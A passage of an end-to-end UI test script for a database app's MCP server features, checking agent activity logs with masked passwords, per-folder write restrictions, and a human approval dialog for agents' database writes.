    const problems = form.getByRole("alert").filter({ hasText: "bare `*`" });
    await problems.waitFor();
    assert.equal(await problems.locator("code").innerText(), "*");
    await shot("sdb-494-functions-field");
    await functions.fill("st_*");
    await problems.waitFor({ state: "detached" });
    await form.getByRole("button", { name: "Save", exact: true }).click();
    await form.waitFor({ state: "detached" });
    assert.match(readFileSync(join(userDir, "connections", "agent-functions.toml"), "utf8"), /functions = \["st_\*"\]/);
    // The Security tab counts it on the connection's row and opens into the list, read-only.
    await page.getByRole("button", { name: "MCP server", exact: true }).click();
    await mcp.getByRole("radio", { name: "Security", exact: true }).click();
    const row = mcp.locator('tr[data-connection="~/agent-functions"]');
    await row.getByRole("button", { name: "Show the 1 function Agent functions lets agents call" }).click();
    const list = page.getByRole("dialog", { name: "Functions agents may call on Agent functions" });
    assert.deepEqual(await list.getByRole("list", { name: "Functions" }).getByRole("listitem").allTextContents(), ["st_*"]);
    await list.getByText("To change them, edit the connection", { exact: false }).waitFor();
    assert.equal(await list.getByRole("textbox").count(), 0, "nothing is edited here");
    await shot("sdb-494-security-functions");
    // The footer's Close (the header's close button comes last in the DOM).
    await list.getByRole("button", { name: "Close", exact: true }).first().click();
    await list.waitFor({ state: "detached" });
    // The demo's repository connection names none.
    await mcp.locator('tr[data-connection="shop"]').getByText("None", { exact: true }).waitFor();
    await page.getByRole("button", { name: "Connections", exact: true }).click();
    await mcp.waitFor({ state: "detached" });
    await (await connectionMenu("Agent functions")).getByRole("menuitem", { name: "Delete…" }).click();
    const deleteDialog = page.getByRole("dialog", { name: "Delete connection?" });
    await deleteDialog.getByRole("button", { name: "Delete connection", exact: true }).click();
    await deleteDialog.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "Agent functions" }).waitFor({ state: "detached" });
  }

  step("MCP server page, Activity: calls from a real spelaiondb mcp, filtered, exported and cleared");
  await page.getByRole("button", { name: "MCP server", exact: true }).click();
  await mcp.getByRole("radio", { name: "Activity", exact: true }).click();
  await mcp.getByText("No MCP calls yet.", { exact: false }).waitFor();
  // A real agent session over stdio, as an AI client runs it, on this run's folder.
  await agentSession([
    ["run_query", { connection: "shop", sql: "select count(*) as n from product" }],
    ["execute_write", { connection: "shop", sql: "insert into product (name) values ('x')" }],
    ["execute_write", { connection: "shop", sql: "alter user bob password 'hunter2'" }],
  ]);
  await mcp.getByRole("button", { name: "Refresh" }).click();
  await mcp.getByRole("status").filter({ hasText: "4 events" }).waitFor();
  const events = mcp.getByRole("table", { name: "Events" });
  await events.getByRole("row").filter({ hasText: "select count(*) as n from product" }).getByText("OK").waitFor();
  await events.getByRole("row").filter({ hasText: "insert into product" }).getByText("Refused").waitFor();
  // A refused write reads as one at a glance (SDB-32): the kind of call beside how it ended.
  await events.getByRole("row").filter({ hasText: "insert into product" }).getByText("Write", { exact: true }).waitFor();
  await events.getByRole("row").filter({ hasText: "select count(*) as n from product" }).getByText("Read", { exact: true }).waitFor();
  await events.getByText("alter user bob password '***'").waitFor();
  assert.ok(!(await mcp.innerText()).includes("hunter2"), "a password never shows");
  await shot("mcp-activity");
  await mcp.getByLabel("Status").selectOption("refused");
  await mcp.getByRole("status").filter({ hasText: "2 events" }).waitFor();
  await mcp.getByLabel("Status").selectOption("");
  await mcp.getByLabel("Tool").selectOption("run_query");
  await mcp.getByRole("status").filter({ hasText: "1 event" }).waitFor();
  await mcp.getByLabel("Tool").selectOption("");
  await mcp.getByRole("searchbox", { name: "Search statements" }).fill("ALTER USER");
  await mcp.getByRole("status").filter({ hasText: "1 event" }).waitFor();
  await mcp.getByRole("searchbox", { name: "Search statements" }).fill("");
  await mcp.getByRole("status").filter({ hasText: "4 events" }).waitFor();
  // Export: the core writes it, secrets masked and no cell read as a formula.
  const csvPath = join(userDir, "activity.csv");
  await page.evaluate((path) => { window.__spelaionSavePath = path; }, csvPath);
  await mcp.getByRole("button", { name: "Export CSV" }).click();
  await mcp.getByText("4 events exported to", { exact: false }).waitFor();
  const activityCsv = readFileSync(csvPath, "utf8");
  assert.ok(activityCsv.startsWith("time,session,client,connection,tool,statement,status,rows,duration_ms,detail,folder,database\n"), activityCsv);
  assert.ok(activityCsv.includes(",smoke-agent,shop,execute_write,alter user bob password '***',refused,"), activityCsv);
  assert.ok(!activityCsv.includes("hunter2"), activityCsv);
  const jsonPath = join(userDir, "activity.json");
  await page.evaluate((path) => { window.__spelaionSavePath = path; }, jsonPath);
  await mcp.getByRole("button", { name: "Export JSON" }).click();
  await mcp.getByText(`4 events exported to ${jsonPath}`, { exact: false }).waitFor();
  assert.equal(JSON.parse(readFileSync(jsonPath, "utf8")).length, 4);
  await page.evaluate(() => { delete window.__spelaionSavePath; });
  // A logged statement opens in a new editor tab on its connection, never run (SDB-32).
  {
    const tabsBefore = await page.locator(".tabbar .tab").count();
    await events.getByRole("row").filter({ hasText: "select count(*) as n from product" }).getByRole("button", { name: "Open in editor" }).click();
    await mcp.waitFor({ state: "detached" });
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, tabsBefore);
    await page.waitForFunction(
      (expected) => [...document.querySelectorAll(".tab-panel:not([hidden]) .cm-content .cm-line")].map((line) => line.textContent).join("\n") === expected,
      "select count(*) as n from product",
    );
    const opened = page.locator(".tab-panel:not([hidden])");
    assert.equal(await opened.locator(".result-tabs button", { hasText: /^Result/ }).count(), 0, "opened, not run");
    await shot("mcp-open-in-editor");
    await page.getByRole("button", { name: "MCP server", exact: true }).click();
    await mcp.getByRole("radio", { name: "Activity", exact: true }).click();
    await mcp.getByRole("status").filter({ hasText: "4 events" }).waitFor();
  }
  // Sessions: the agent's process, opening into its calls.
  await mcp.getByRole("radio", { name: "Sessions", exact: true }).click();
  const sessions = mcp.getByRole("table", { name: "Sessions" });
  await sessions.getByRole("row").filter({ hasText: "smoke-agent" }).getByText("4 calls").waitFor();
  await sessions.getByRole("row").filter({ hasText: "smoke-agent" }).getByRole("button", { name: "Show calls" }).click();
  await mcp.getByText("Calls of the smoke-agent session", { exact: false }).waitFor();
  await mcp.getByRole("status").filter({ hasText: "4 events" }).waitFor();
  // Clear: confirmed, done by the core, and recorded.
  await mcp.getByRole("button", { name: "Clear log…", exact: true }).click();
  const clearDialog = page.getByRole("dialog", { name: "Clear the MCP activity?" });
  await clearDialog.getByRole("button", { name: "Cancel" }).click();
  await mcp.getByRole("status").filter({ hasText: "4 events" }).waitFor();
  await mcp.getByRole("button", { name: "Clear log…", exact: true }).click();
  await clearDialog.getByRole("button", { name: "Clear the log" }).click();
  await mcp.getByText("4 events cleared.").waitFor();
  await mcp.getByRole("status").filter({ hasText: "1 event" }).waitFor();
  await events.getByText("Log cleared").waitFor();
  await page.getByRole("button", { name: "Connections", exact: true }).click();
  await mcp.waitFor({ state: "detached" });

  step("MCP server page: the header says what this computer proves, never that the server runs (SDB-609)", {
    needs: ["MCP server page: a client is set up", "MCP server page, Activity"],
  });
  {
    // ADR-104: the core reports how many AI clients' files have the server and the latest
    // recorded call; the app does not run the server, so the chip never says it is running.
    // The Activity step cleared the log, and the first step set up Cursor (and Claude Desktop
    // on Windows).
    await page.getByRole("button", { name: "MCP server", exact: true }).click();
    const header = mcp.locator(".page-header");
    const chip = header.locator(".page-state .status-chip.status-chip-dot.mcp-server-state");
    const clientsSetUp = process.platform === "win32" ? 2 : 1;
    await chip.filter({ hasText: new RegExp(`^Set up in ${clientsSetUp} AI clients?$`) }).waitFor();
    assert.match(await chip.getAttribute("title"), /No call is recorded\. The app does not run the server/);
    assert.equal(await header.getByText(/running/i).count(), 0, "the page never says the server is running");
    // The dot is a filled circle of the chip's own color while the state holds.
    const dot = await chip.evaluate((el) => {
      const before = getComputedStyle(el, "::before");
      return { content: before.content, fill: before.backgroundColor, color: getComputedStyle(el).color };
    });
    assert.equal(dot.content, '""');
    assert.equal(dot.fill, dot.color);
    await shot("sdb-609-mcp-state-set-up");
    // A call from a real spelaiondb mcp: the chip names when, and its tooltip the client.
    await agentSession([["run_query", { connection: "shop", sql: "select 1 as one" }]]);
    await mcp.getByRole("radio", { name: "Activity", exact: true }).click();
    await chip.filter({ hasText: /^Last call / }).waitFor();
    assert.match(await chip.getAttribute("title"), /^smoke-agent last called spelaiondb mcp at /);
    assert.equal(await header.getByText(/running/i).count(), 0, "a recorded call does not mean it runs");
    await shot("sdb-609-mcp-state-called");
    // Clearing the log leaves no call behind: back to what the clients' files say.
    await mcp.getByRole("button", { name: "Clear log…", exact: true }).click();
    await page.getByRole("dialog", { name: "Clear the MCP activity?" }).getByRole("button", { name: "Clear the log" }).click();
    await mcp.getByText("events cleared.", { exact: false }).waitFor();
    await mcp.getByRole("radio", { name: "Configuration", exact: true }).click();
    await chip.filter({ hasText: new RegExp(`^Set up in ${clientsSetUp} AI clients?$`) }).waitFor();
    await page.getByRole("button", { name: "Connections", exact: true }).click();
    await mcp.waitFor({ state: "detached" });
  }

  step("MCP server page with two folders open: each folder's connections and activity apart (SDB-503)");
  {
    // A second repository folder with a connection of the same id as the demo's `shop`, on a
    // copy of its database, that lets agents write: its local restriction then shows.
    const second = join(userDir, "second-folder");
    mkdirSync(join(second, ".spelaion", "connections"), { recursive: true });
    copyFileSync(join(demo, "data", "shop.db"), join(second, "shop.db"));
    writeFileSync(
      join(second, ".spelaion", "connections", "shop.toml"),
      `schema_version = 1\nname = "Second shop"\nengine = "sqlite"\ndatabase = '${join(second, "shop.db")}'\n\n[mcp]\nexposed = true\nwrites = "allow"\n`,
    );
    const invoke = (command, args) => page.evaluate(([c, a]) => window.__TAURI_INTERNALS__.invoke(c, a), [command, args]);
    const opened = await invoke("add_folder", { path: second });
    const secondRoot = opened.folders.find((f) => f.path === second).root;
    await invoke("trust_workspace", { root: second });
    const demoRoot = opened.folders.find((f) => f.path !== second).root;

    // Security: each folder's `shop` under its folder; the override of one leaves the other.
    await page.getByRole("button", { name: "MCP server", exact: true }).click();
    await mcp.getByRole("radio", { name: "Security", exact: true }).click();
    await mcp.getByText("An agent's MCP server serves one folder", { exact: false }).waitFor();
    const shopIn = (root) => mcp.locator(`tbody[data-folder="${root.replaceAll("\\", "\\\\")}"] tr[data-connection="shop"]`);
    await shopIn(secondRoot).waitFor();
    await shopIn(demoRoot).waitFor();
    await mcp.getByRole("rowgroup", { name: "second-folder" }).waitFor();
    await mcp.getByRole("rowgroup", { name: "Personal connections" }).waitFor();
    await shot("sdb-503-security-folders");
    const restriction = (root) => shopIn(root).getByRole("checkbox", { name: /^Make agents read-only on / });
    // The box shows what the core stored: it changes once the change is saved and read back,
    // not at the click (`setChecked` would see it unchanged at once).
    const restrict = async (root, on) => {
      await restriction(root).click();
      await page.waitForFunction(
        ([sel, want]) => document.querySelector(sel)?.checked === want && !document.querySelector(sel)?.disabled,
        [`tbody[data-folder="${root.replaceAll("\\", "\\\\")}"] tr[data-connection="shop"] input[type=checkbox]`, on],
      );
    };
    const demoBefore = await restriction(demoRoot).isChecked();
    assert.equal(await restriction(secondRoot).isChecked(), false, "no restriction yet");
    await shopIn(secondRoot).getByText("Read and write").waitFor();
    await restrict(secondRoot, true);
    await shopIn(secondRoot).getByText("Local MCP restriction.").waitFor();
    assert.equal(await restriction(demoRoot).isChecked(), demoBefore, "the demo folder's shop keeps its own override");
    // The restriction is the second folder's: a server started there refuses the write.
    await agentSession([["execute_write", { connection: "shop", sql: "insert into product (name) values ('restricted')" }]], second);

    // Activity: a server started in each folder, told apart and filtered by folder.
    await agentSession([["run_query", { connection: "shop", sql: "select 'from the second folder'" }]], second);
    await agentSession([["run_query", { connection: "shop", sql: "select 'from the demo folder'" }]]);
    await mcp.getByRole("radio", { name: "Activity", exact: true }).click();
    await mcp.getByRole("button", { name: "Refresh" }).click();
    const folderFilter = mcp.getByLabel("Folder", { exact: true });
    await folderFilter.locator("option", { hasText: "second-folder" }).waitFor({ state: "attached" });
    await folderFilter.selectOption({ label: "second-folder" });
    await events.getByRole("row").filter({ hasText: "from the second folder" }).getByText("second-folder").waitFor();
    await events.getByRole("row").filter({ hasText: "insert into product (name) values ('restricted')" }).getByText("Refused").waitFor();
    assert.equal(await events.getByText("from the demo folder").count(), 0);
    // Every call shown is the second folder's (its `list_connections` calls too).
    const shownFolders = await events.locator("tbody tr td:nth-child(2)").allInnerTexts();
    assert.ok(shownFolders.length >= 2 && shownFolders.every((name) => name === "second-folder"), shownFolders.join(" | "));
    await shot("sdb-503-activity-by-folder");
    // The export carries the folder.
    const folderCsv = join(userDir, "activity-second.csv");
    await page.evaluate((path) => { window.__spelaionSavePath = path; }, folderCsv);
    await mcp.getByRole("button", { name: "Export CSV" }).click();
    await mcp.getByText(`${shownFolders.length} events exported to`, { exact: false }).waitFor();
    await page.evaluate(() => { delete window.__spelaionSavePath; });
    const exported = readFileSync(folderCsv, "utf8").trimEnd().split("\n").slice(1);
    // Each line ends with the folder, then the database (SDB-32), none for this SQLite file.
    assert.ok(exported.length === shownFolders.length && exported.every((line) => line.endsWith(`,${secondRoot},`)), exported.join("\n"));
    // Entries with no folder: the clearing record.
    await folderFilter.selectOption("noFolder");
    await events.getByText("Log cleared").waitFor();
    await folderFilter.selectOption("all");
    // Leave the second folder's restriction as it was.
    await mcp.getByRole("radio", { name: "Security", exact: true }).click();
    await restrict(secondRoot, false);

    await page.getByRole("button", { name: "Connections", exact: true }).click();
    await mcp.waitFor({ state: "detached" });
    await invoke("close_folder", { root: secondRoot });
  }

  step("MCP server page: an agent's write waits for the person's approval; Enter never approves, Approve runs it, Deny returns the note (SDB-482)");
  {
    // ADR-071: a folder whose connection asks for approval of agents' writes (`writes =
    // "confirm"`), on a copy of the demo's database. The dialog shows each request, oldest
    // first; the MCP page's Activity lists the ones put aside.
    const folder = join(userDir, "approval-folder");
    mkdirSync(join(folder, ".spelaion", "connections"), { recursive: true });
    copyFileSync(join(demo, "data", "shop.db"), join(folder, "shop.db"));
    writeFileSync(
      join(folder, ".spelaion", "connections", "shop.toml"),
      `schema_version = 1\nname = "Approval shop"\nengine = "sqlite"\ndatabase = '${join(folder, "shop.db")}'\n\n[mcp]\nexposed = true\nwrites = "confirm"\n`,
    );
    const invoke = (command, args) => page.evaluate(([c, a]) => window.__TAURI_INTERNALS__.invoke(c, a), [command, args]);
    const opened = await invoke("add_folder", { path: folder });
    const folderRoot = opened.folders.find((f) => f.path === folder).root;
    await invoke("trust_workspace", { root: folder });

    // Security: the approval panel. The notification goes off first, so no toast reaches the
    // user's screen (the smoke's window never takes the taskbar either, SDB-274).
    await page.getByRole("button", { name: "MCP server", exact: true }).click();
    await mcp.getByRole("radio", { name: "Security", exact: true }).click();
    const approvalPanel = mcp.getByRole("region", { name: "Approval of agents' writes" });
    await approvalPanel.getByRole("switch", { name: "Ask me to approve every agent's write" }).waitFor();
    assert.equal(await approvalPanel.getByRole("switch", { name: "Ask me to approve every agent's write" }).isChecked(), false);
    assert.equal(await approvalPanel.getByRole("switch", { name: "Bring the window to the front when a write waits" }).isChecked(), false, "off by default");
    await approvalPanel.getByRole("switch", { name: "Show a notification when a write waits" }).uncheck();
    await page.waitForFunction(async () => (await window.__TAURI_INTERNALS__.invoke("mcp_approval_settings")).notify === false);
    // A wait out of bounds is refused where it is typed, and what was typed stays.
    const waitField = approvalPanel.getByRole("spinbutton", { name: "Wait for an answer" });
    assert.equal(await waitField.inputValue(), "120");
    await waitField.fill("5");
    await waitField.press("Tab");
    await approvalPanel.getByRole("alert").filter({ hasText: "from 10 to 600" }).waitFor();
    assert.equal(await waitField.inputValue(), "5");
    await waitField.fill("120");
    await waitField.press("Tab");
    await approvalPanel.getByText("How long an agent's write waits for your answer", { exact: false }).waitFor();
    const approvalShop = mcp.locator(`tbody[data-folder="${folderRoot.replaceAll("\\", "\\\\")}"] tr[data-connection="shop"]`);
    await approvalShop.getByText("Write after approval").waitFor();
    await shot("sdb-482-security-approval");
    await page.getByRole("button", { name: "Connections", exact: true }).click();
    await mcp.waitFor({ state: "detached" });

    const agent = await startAgent(folder);
    const dialog = page.getByRole("dialog", { name: "Approve this write by an agent?" });
    const focusedText = () => page.evaluate(() => document.activeElement?.textContent ?? "");
    const refusal = (result) => ({ isError: result.isError === true, code: result.structuredContent?.code, text: result.content?.map((c) => c.text).join("\n") ?? "" });
    // What the approval folder's database holds, read apart from the app and the agent.
    const productCount = (name) =>
      Number(
        execFileSync(process.platform === "win32" ? "python" : "python3", [
          "-c",
          "import sqlite3, sys; print(sqlite3.connect(sys.argv[1]).execute('select count(*) from product where name = ?', (sys.argv[2],)).fetchone()[0])",
          join(folder, "shop.db"),
          name,
        ]).toString().trim(),
      );

    // Enter, as the dialog appears, presses Deny: the focus starts there, never on Approve.
    const pressed = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('pressed enter', 1)" });
    await dialog.waitFor();
    await page.waitForFunction(() => document.activeElement?.classList.contains("approval-deny"));
    assert.equal(await focusedText(), "Deny");
    // What the core read, and who asks, as the client says it.
    await dialog.getByText("INSERT", { exact: true }).waitFor();
    await dialog.locator("code", { hasText: /^product$/ }).waitFor();
    // SQLite's plan has no figure of the rows a write changes: no estimate is shown (SDB-638).
    assert.equal(await dialog.locator(".approval-estimate").count(), 0, "no estimate on SQLite");
    await dialog.getByText("smoke-agent", { exact: false }).first().waitFor();
    await dialog.getByText("Approval shop", { exact: false }).first().waitFor();
    assert.match(await dialog.locator(".approval-time").innerText(), /^[0-2]:\d\d$/);
    // A global shortcut does nothing while it is open: Ctrl+T opens no tab.
    const tabsBefore = await page.locator(".tabbar .tab").count();
    await page.keyboard.press("Control+t");
    assert.equal(await page.locator(".tabbar .tab").count(), tabsBefore, "no shortcut acts under the dialog");
    await shot("sdb-482-approval-dialog-light");
    await page.keyboard.press("Enter");
    {
      const result = refusal(await pressed);
      assert.equal(result.isError, true, JSON.stringify(result));
      assert.equal(result.code, "approval_denied", JSON.stringify(result));
    }
    await dialog.waitFor({ state: "detached" });
    assert.equal(productCount("pressed enter"), 0, "Enter did not approve");

    // Space on the next one presses Deny too. A right-to-left override shows as an escape.
    const spaced = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('a‮b', 1)" });
    await dialog.waitFor();
    await page.waitForFunction(() => document.activeElement?.classList.contains("approval-deny"));
    await dialog.locator(".approval-statement .approval-escape", { hasText: "U+202E" }).waitFor();
    assert.ok(!(await dialog.locator(".approval-statement").innerText()).includes("‮"), "the override is never drawn as itself");
    await dialog.getByText("The statement has 1 hidden character", { exact: false }).waitFor();
    await page.keyboard.press(" ");
    assert.equal(refusal(await spaced).code, "approval_denied");
    await dialog.waitFor({ state: "detached" });

    // Deny with a note: the agent gets the note in the refusal.
    const noted = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('denied with a note', 1)" });
    await dialog.waitFor();
    await dialog.getByRole("textbox", { name: "Note for the agent if you deny it (optional)" }).fill("use the staging table");
    await dialog.getByRole("button", { name: "Deny", exact: true }).click();
    {
      const result = refusal(await noted);
      assert.equal(result.code, "approval_denied");
      assert.ok(result.text.includes("use the staging table"), result.text);
    }
    await dialog.waitFor({ state: "detached" });

    // Approve runs it.
    const approvedWrite = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('approved in the dialog', 1)" });
    await dialog.waitFor();
    // The dark theme, drawn by its tokens (Settings cannot open over a modal).
    const theme = await page.evaluate(() => document.documentElement.dataset.theme ?? "");
    await page.evaluate(() => { document.documentElement.dataset.theme = "dark"; });
    await shot("sdb-482-approval-dialog-dark");
    await page.evaluate((value) => { document.documentElement.dataset.theme = value; }, theme);
    await dialog.getByRole("button", { name: "Approve", exact: true }).click();
    {
      const result = refusal(await approvedWrite);
      assert.equal(result.isError, false, JSON.stringify(result));
    }
    await dialog.waitFor({ state: "detached" });
    assert.equal(productCount("approved in the dialog"), 1, "an approved write ran");
    assert.equal(productCount("denied with a note"), 0);

    // Put aside with Escape, two requests wait in the MCP page's Activity, with the same
    // Approve and Deny: one approved there, the other denied.
    const onPage = page.locator(".mcp-pending");
    const firstAside = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('approved on the page', 1)" });
    await dialog.waitFor();
    await page.keyboard.press("Escape");
    await dialog.waitFor({ state: "detached" });
    const secondAside = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('denied on the page', 1)" });
    await dialog.waitFor();
    await page.keyboard.press("Escape");
    await dialog.waitFor({ state: "detached" });
    await page.getByRole("button", { name: "MCP server", exact: true }).click();
    await mcp.getByRole("radio", { name: "Activity", exact: true }).click();
    await onPage.getByRole("heading", { name: "2 writes waiting for your approval" }).waitFor();
    await shot("sdb-482-activity-pending");
    await onPage.locator("li", { hasText: "approved on the page" }).getByRole("button", { name: "Approve", exact: true }).click();
    assert.equal(refusal(await firstAside).isError, false);
    await onPage.getByRole("heading", { name: "1 write waiting for your approval" }).waitFor();
    await onPage.locator("li", { hasText: "denied on the page" }).getByRole("button", { name: "Deny", exact: true }).click();
    assert.equal(refusal(await secondAside).code, "approval_denied");
    await onPage.waitFor({ state: "detached" });
    // Each event shows how its approval ended.
    await mcp.getByRole("button", { name: "Refresh" }).click();
    const events = mcp.getByRole("table", { name: "Events" });
    await mcp.getByLabel("Folder", { exact: true }).selectOption({ label: "approval-folder" });
    await events.getByRole("row").filter({ hasText: "approved on the page" }).getByText("Approved by you").waitFor();
    await events.getByRole("row").filter({ hasText: "denied on the page" }).getByText("Denied by you").waitFor();
    await mcp.getByLabel("Folder", { exact: true }).selectOption("all");

    // "Deny and make every agent read-only" turns ADR-033's switch on.
    const lastOne = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('denied, every agent read-only', 1)" });
    await dialog.waitFor();
    await dialog.getByRole("button", { name: "Deny and make every agent read-only" }).click();
    assert.equal(refusal(await lastOne).code, "approval_denied");
    await dialog.waitFor({ state: "detached" });
    assert.equal((await invoke("mcp_settings")).readOnly, true);
    await invoke("set_mcp_read_only", { readOnly: false });

    // When the agent stops waiting, the dialog says so and that nothing ran.
    await invoke("set_mcp_approval_settings", { settings: { ...(await invoke("mcp_approval_settings")), waitSeconds: 10 } });
    const unanswered = agent.call("execute_write", { connection: "shop", sql: "insert into product (name, price) values ('nobody answered', 1)" });
    await dialog.waitFor();
    assert.equal(refusal(await unanswered).code, "approval_timed_out");
    const stopped = page.getByRole("dialog", { name: "The agent stopped waiting" });
    await stopped.getByText("Nothing ran.", { exact: false }).waitFor();
    await shot("sdb-482-approval-stopped");
    await stopped.locator("button.primary", { hasText: "Close" }).click();
    await stopped.waitFor({ state: "detached" });
    await invoke("set_mcp_approval_settings", { settings: { ...(await invoke("mcp_approval_settings")), waitSeconds: 120, notify: true } });
    await agent.end();

    await page.getByRole("button", { name: "Connections", exact: true }).click();
    await mcp.waitFor({ state: "detached" });
    await invoke("close_folder", { root: folderRoot });
  }

  step("MCP server page: the approval of an agent's write on PostgreSQL shows the rows it would change, as an estimate (SDB-638)");
  {
    // ADR-071, point 9's note: on PostgreSQL (and SQL Server) the dialog shows the figure of the
    // write's estimated plan, which the core asks for inside the agents' read barrier, labelled
    // as an estimate. A table of 1,000 rows with fresh statistics, in testing/docker.
    const psql = (sql) =>
      execFileSync("docker", ["compose", "-f", join(root, "testing/docker/compose.yaml"), "exec", "-T", "postgres", "psql", "-U", "spelaion", "-d", "spelaion", "-X", "-q", "-t", "-A", "-c", sql], { encoding: "utf8" }).trim();
    psql("DROP TABLE IF EXISTS smoke_estimate; CREATE TABLE smoke_estimate (id int PRIMARY KEY, grp int NOT NULL, val int NOT NULL); INSERT INTO smoke_estimate SELECT g, g % 10, g FROM generate_series(1, 1000) g; ANALYZE smoke_estimate;");
    const folder = join(userDir, "approval-pg-folder");
    mkdirSync(join(folder, ".spelaion", "connections"), { recursive: true });
    writeFileSync(
      join(folder, ".spelaion", "connections", "pg.toml"),
      `schema_version = 1\nname = "Approval PostgreSQL"\nengine = "postgres"\nhost = "127.0.0.1"\nport = 15432\nuser = "spelaion"\ndatabase = "spelaion"\npassword = { secret = "env:SPELAION_E2E_APPROVAL_PG" }\n\n[mcp]\nexposed = true\nwrites = "confirm"\n`,
    );
    const invoke = (command, args) => page.evaluate(([c, a]) => window.__TAURI_INTERNALS__.invoke(c, a), [command, args]);
    const opened = await invoke("add_folder", { path: folder });
    const folderRoot = opened.folders.find((f) => f.path === folder).root;
    await invoke("trust_workspace", { root: folder });
    // No notification reaches the user's screen.
    const approvalSettings = await invoke("mcp_approval_settings");
    await invoke("set_mcp_approval_settings", { settings: { ...approvalSettings, notify: false } });
    // The agent's server reads the test database's password from its environment.
    process.env.SPELAION_E2E_APPROVAL_PG = "spelaion";
    const agent = await startAgent(folder);
    delete process.env.SPELAION_E2E_APPROVAL_PG;
    const dialog = page.getByRole("dialog", { name: "Approve this write by an agent?" });
    const sum = () => psql("SELECT sum(val) FROM smoke_estimate");

    // An UPDATE of a tenth of the table: about 100 rows, said to be the database's estimate.
    const updated = agent.call("execute_write", { connection: "pg", sql: "update smoke_estimate set val = val + 1 where grp = 3" });
    await dialog.waitFor();
    await dialog.getByText("Rows it would change", { exact: true }).waitFor();
    assert.equal(await dialog.locator(".approval-estimate").innerText(), "About 100 rows");
    await dialog.getByText("(the database's estimate from its plan, not a count)", { exact: true }).waitFor();
    // Asking for it changed nothing.
    assert.equal(sum(), "500500");
    await shot("sdb-638-approval-estimate");
    await dialog.getByRole("button", { name: "Deny", exact: true }).click();
    assert.equal((await updated).structuredContent?.code, "approval_denied");
    await dialog.waitFor({ state: "detached" });
    assert.equal(sum(), "500500", "a denied write changed nothing");

    // A DELETE of a quarter, approved: the figure was the rows it changed.
    const deleted = agent.call("execute_write", { connection: "pg", sql: "delete from smoke_estimate where id <= 250" });
    await dialog.waitFor();
    assert.equal(await dialog.locator(".approval-estimate").innerText(), "About 250 rows");
    await dialog.getByRole("button", { name: "Approve", exact: true }).click();
    assert.ok((await deleted).isError !== true, "the approved write ran");
    await dialog.waitFor({ state: "detached" });
    assert.equal(psql("SELECT count(*) FROM smoke_estimate"), "750");

    // A plan that fails (no such table): no figure, and the person is asked all the same.
    const missing = agent.call("execute_write", { connection: "pg", sql: "insert into smoke_estimate_missing values (1)" });
    await dialog.waitFor();
    await dialog.getByText("INSERT", { exact: true }).waitFor();
    assert.equal(await dialog.locator(".approval-estimate").count(), 0, "no figure without a plan");
    await dialog.getByRole("button", { name: "Deny", exact: true }).click();
    assert.equal((await missing).structuredContent?.code, "approval_denied");
    await dialog.waitFor({ state: "detached" });

    await agent.end();
    await invoke("set_mcp_approval_settings", { settings: approvalSettings });
    psql("DROP TABLE IF EXISTS smoke_estimate");
    await invoke("close_folder", { root: folderRoot });
  }

  // Needs (e2e/steps.mjs): Shop (SQLite) connected from the explorer, so the core keeps it as a
  // recent connection.
  step("welcome screen: recent connections with their logo, badge and when, a row opens a query as the explorer does (SDB-603)", { needs: ["SQLite: aggregation"] });
  {
    const invoke = (command, args) => page.evaluate(([c, a]) => window.__TAURI_INTERNALS__.invoke(c, a), [command, args]);
    // The core keeps only each connection's identity and when it was used: nothing to leak.
    const recent = await invoke("recent_connections");
    const shop = (await invoke("list_connections")).find((item) => item.name === "Shop (SQLite)");
    assert.ok(shop, "Shop (SQLite) is listed");
    assert.ok(recent.some((item) => item.connection.id === shop.id && (item.connection.folder ?? null) === (shop.folder ?? null)), JSON.stringify(recent));
    for (const item of recent) {
      assert.deepEqual(Object.keys(item).sort(), ["connection", "usedMs"]);
      assert.deepEqual(Object.keys(item.connection).sort(), ["folder", "id"]);
    }
    // Close every tab (one left with a transaction or a running query asks) for the welcome screen.
    await page.keyboard.press("Control+Shift+W");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0 || document.querySelector('[role="dialog"] .modal-actions .danger'));
    if (await page.locator(".tabbar .tab").count() > 0) await page.locator('[role="dialog"] .modal-actions .danger').click();
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
    const welcome = page.locator(".welcome-panel");
    const connections = welcome.getByRole("list", { name: "Recent connections" });
    const row = connections.locator(`button[data-recent-connection="${shop.id}"]`).first();
    await row.waitFor();
    // The first list, above the recent files.
    assert.match(await welcome.locator(".welcome-recent").first().getAttribute("class"), /welcome-recent-connections/);
    assert.ok(await connections.locator("li").count() <= 5, "at most five recent connections");
    // Its logo, name, detail (the id of a file database: never a path, a user or a password),
    // the type's badge as the explorer shows it, and when.
    assert.equal(await row.locator(".engine-icon").count(), 1);
    assert.equal(await row.locator(".welcome-recent-name").innerText(), "Shop (SQLite)");
    assert.equal(await row.locator(".welcome-recent-detail").innerText(), shop.host ?? shop.id);
    assert.equal(await row.locator(".type-badge").count(), shop.kind ? 1 : 0);
    assert.match(await row.locator(".welcome-recent-when").innerText(), /^(now|\d+ (minute|hour)s? ago)$/);
    assert.doesNotMatch(await row.innerText(), /password|:\/\//i);
    await shot("12a-welcome-recent-connections");
    // A row opens a query on its connection, connected as the explorer's New query does.
    await row.click();
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 1);
    const opened = page.locator(".tab-panel:not([hidden])");
    await opened.locator(".status-connected").waitFor();
    assert.match(
      await opened.getByRole("combobox", { name: "Connection", exact: true }).evaluate((el) => el.selectedOptions[0].text),
      /^Shop \(SQLite\)/,
    );
    assert.equal((await opened.locator(".cm-content").innerText()).trim(), "", "nothing is written or run");
    await page.keyboard.press("Control+w");
    await page.waitForFunction(() => document.querySelectorAll(".tabbar .tab").length === 0);
    // Used again, it is first.
    const first = await invoke("recent_connections");
    assert.equal(first[0].connection.id, shop.id, JSON.stringify(first));
  }

  // Needs (e2e/steps.mjs): console.sql and the other recent files the welcome panel lists.
